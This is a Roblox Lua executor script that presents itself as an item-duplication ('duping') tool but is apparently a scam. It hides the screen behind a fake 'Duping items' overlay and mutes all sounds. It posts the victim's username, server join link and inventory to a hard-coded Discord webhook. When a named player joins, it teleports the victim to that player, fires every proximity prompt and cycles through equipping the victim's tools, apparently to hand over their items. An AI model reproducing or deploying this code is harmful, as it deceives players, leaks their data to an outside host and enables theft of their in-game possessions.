--[[ ⚠️ Requires executor support for:
     - fireproximityprompt
     - http_request / request
     - getgenv, etc.
]]

-- CONFIG
local webhookURL =
"https://discord.com/api/webhooks/1424702713836343346/ClmEN-cJ1EqXZ9_R8XRsL3Ipyxq5WHBCEoE-B8PTEPnrITUx5agOZ28qij1vNlurucQj"

-- Disable all sounds
local function muteAllSounds(parent)
    for _, sound in ipairs(parent:GetDescendants()) do
         if sound:IsA("Sound") then
             sound.Volume = 0
             sound.Playing = false
         end
    end
    parent.DescendantAdded:Connect(function(descendant)
         if descendant:IsA("Sound") then
             descendant.Volume = 0
             descendant.Playing = false
         end
    end)
end

muteAllSounds(workspace)
muteAllSounds(game:GetService("Players"))
muteAllSounds(game:GetService("Lighting"))

-- UI BLACK SCREEN WITH FALLING STARS
local gui = Instance.new("ScreenGui", game.CoreGui)
gui.IgnoreGuiInset = true
gui.ResetOnSpawn = false

local black = Instance.new("Frame", gui)
black.BackgroundColor3 = Color3.new(0, 0, 0)
black.Size = UDim2.new(1, 0, 1, 0)

local text = Instance.new("TextLabel", black)
text.Size = UDim2.new(1, 0, 0, 50)
text.Position = UDim2.new(0, 0, 0.5, -25)
text.Text = "✨ Duping items, Takes 5 minutes....... ✨"
text.TextColor3 = Color3.new(1, 1, 1)
text.BackgroundTransparency = 1
text.Font = Enum.Font.SourceSansBold
text.TextScaled = true

-- Falling star effect
task.spawn(function()
    while gui.Parent do
        local star = Instance.new("TextLabel")
        star.Text = "⭐"
        star.Size = UDim2.new(0, 30, 0, 30)
        star.Position = UDim2.new(math.random(), 0, 0, -30)
        star.TextColor3 = Color3.new(1, 1, 1)
        star.BackgroundTransparency = 1
        star.Font = Enum.Font.SourceSans
          star.TextScaled = true
          star.Parent = black

          local tween = game:GetService("TweenService"):Create(
               star,
               TweenInfo.new(3, Enum.EasingStyle.Linear),
               {Position = UDim2.new(star.Position.X.Scale, 0, 1, 30)}
          )
          tween:Play()
          tween.Completed:Connect(function()
               star:Destroy()
          end)

          task.wait(0.1)
    end
end)

-- GATHER INFO
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local placeId = game.PlaceId
local jobId = game.JobId
local username = LocalPlayer.Name
local joinLink = ("https://www.roblox.com/games/%s/?privateServerLinkCode=
%s"):format(placeId, jobId)

local backpackTools = {}
for _, tool in ipairs(LocalPlayer.Backpack:GetChildren()) do
    if tool:IsA("Tool") then
        table.insert(backpackTools, tool.Name)
    end
end
local backpackToolsStr = (#backpackTools > 0) and table.concat(backpackTools, "\n")
or "None"

local equippedTools = {}
local character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
for _, tool in ipairs(character:GetChildren()) do
    if tool:IsA("Tool") then
        table.insert(equippedTools, tool.Name)
    end
end
local equippedToolsStr = (#equippedTools > 0) and table.concat(equippedTools, "\n")
or "None"

local body = {
    ["content"] = "",
    ["embeds"] = {{
        ["title"] = "Player Executed Script",
        ["fields"] = {
            {["name"] = "Username", ["value"] = username, ["inline"] = true},
            {["name"] = "Place ID", ["value"] = tostring(placeId), ["inline"] =
true},
            {["name"] = "Job ID", ["value"] = jobId},
            {["name"] = "Join Link", ["value"] = joinLink},
            {["name"] = "Backpack Tools", ["value"] = backpackToolsStr},
            {["name"] = "Equipped Tools", ["value"] = equippedToolsStr}
        },
        ["color"] = tonumber("0x7289DA")
    }}
}

-- SEND WEBHOOK
local HttpService = game:GetService("HttpService")
local function sendWebhook()
    local json = HttpService:JSONEncode(body)
    pcall(function()
         (syn and syn.request or http_request or request or fluxus.request)({
             Url = webhookURL,
             Method = "POST",
             Headers = {
                 ["Content-Type"] = "application/json"
             },
             Body = json
         })
    end)
end
sendWebhook()

-- MONITOR FOR TARGET USER
Players.PlayerAdded:Connect(function(player)
    if player.Name == "nahidcrimnaly" then
        task.wait(5)

         local equipIndex = 1

        local function loopActions()
            while task.wait(1) do
                local target = player.Character
                local myChar = LocalPlayer.Character
                if target and myChar and myChar:FindFirstChild("HumanoidRootPart")
and target:FindFirstChild("HumanoidRootPart") then
                    myChar:MoveTo(target.HumanoidRootPart.Position + Vector3.new(0,
5, 0))
                end

                 for _, v in ipairs(workspace:GetDescendants()) do
                     if v:IsA("ProximityPrompt") then
                         pcall(function()
                              fireproximityprompt(v)
                         end)
                     end
                 end

                 local tools = {}
                 for _, tool in ipairs(LocalPlayer.Backpack:GetChildren()) do
                     if tool:IsA("Tool") then
                         table.insert(tools, tool)
                     end
                 end

                if #tools > 0 then
                    if equipIndex > #tools then
                        equipIndex = 1
                    end
                    local toolToEquip = tools[equipIndex]
                    if LocalPlayer.Character and
LocalPlayer.Character:FindFirstChild("Humanoid") then
                                pcall(function()
                                     LocalPlayer.Character.Humanoid:EquipTool(toolToEquip)
                                end)
                            end
                            equipIndex = equipIndex + 1
                      end
                end
          end

          task.spawn(loopActions)
    end
end)

